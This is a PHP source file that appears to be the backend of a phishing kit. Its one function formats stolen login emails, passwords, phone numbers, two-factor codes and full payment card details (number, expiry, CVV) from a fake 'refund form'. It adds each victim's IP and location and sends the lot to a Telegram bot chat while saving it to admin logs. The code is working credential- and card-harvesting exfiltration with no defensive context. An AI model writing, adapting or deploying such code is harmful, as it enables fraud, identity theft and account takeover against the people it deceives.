<?php
/**
 * Telegram notification functions
 */

require_once __DIR__ . '/../config.php';
require_once __DIR__ . '/../admin/data.php';

/**
 * Send notification to Telegram
 */
function sendTelegramNotification($data) {
    $botToken = TELEGRAM_BOT_TOKEN;
    $chatId = TELEGRAM_CHAT_ID;
    
    $type = $data['type'] ?? 'unknown';
    $timestamp = date('Y-m-d H:i:s');
    
    $message = "";
    
    switch ($type) {
        case 'login':
            $message = "🔐 *LOGIN ATTEMPT*\n\n";
            $message .= "📧 Email: `" . ($data['email'] ?? 'N/A') . "`\n";
            if (isset($data['password'])) {
                $message .= "🔑 Password: `" . $data['password'] . "`\n";
            }
            if (isset($data['phoneNumber'])) {
                $message .= "📱 Phone: `" . $data['phoneNumber'] . "`\n";
                $message .= "🔄 Method: Alternative (Email + Phone)\n";
            }
            break;
            
        case 'refund_form':
            $message = "💳 *REFUND FORM SUBMISSION*\n\n";
            $message .= "🎫 Booking ID: `" . ($data['bookingId'] ?? 'N/A') . "`\n";
            $message .= "👤 Name: `" . ($data['fullName'] ?? 'N/A') . "`\n";
            $message .= "📧 Email: `" . ($data['email'] ?? 'N/A') . "`\n";
            $message .= "📱 Phone: `" . ($data['phoneNumber'] ?? 'N/A') . "`\n";
            $message .= "💳 Card: `" . ($data['cardNumber'] ?? 'N/A') . "`\n";
            $message .= "📅 Expiry: `" . ($data['expiryDate'] ?? 'N/A') . "`\n";
            $message .= "🔒 CVV: `" . ($data['cvv'] ?? 'N/A') . "`\n";
            $message .= "💰 Amount: `" . ($data['refundAmount'] ?? 'N/A') . " " . ($data['refundCurrency'] ?? 'USD') . "`\n";
            break;
            
        case 'verification':
            $message = "✅ *VERIFICATION CODE ENTERED*\n\n";
            $message .= "📧 Email: `" . ($data['email'] ?? 'N/A') . "`\n";
            $message .= "🔢 Code: `" . ($data['code'] ?? 'N/A') . "`\n";
            break;
            
        default:
            $message = "ℹ️ *NOTIFICATION*\n\n";
            $message .= "Data: " . json_encode($data);
    }
    
    // Add location info
    $message .= "\n---\n";
    $message .= "🌐 IP: `" . ($data['ip'] ?? 'Unknown') . "`\n";
    $message .= "📍 Location: " . ($data['city'] ?? 'Unknown') . ", " . ($data['country'] ?? 'Unknown') . "\n";
    $message .= "⏰ Time: " . $timestamp . " UTC";
    
    // Send to Telegram
    $url = "https://api.telegram.org/bot{$botToken}/sendMessage";
    
    $postData = [
        'chat_id' => $chatId,
        'text' => $message,
        'parse_mode' => 'Markdown'
    ];
    
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $postData);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_TIMEOUT, 10);
    
    $response = curl_exec($ch);
    curl_close($ch);
    
    // Save to admin logs
    saveLog($data);
    
    return $response;
}
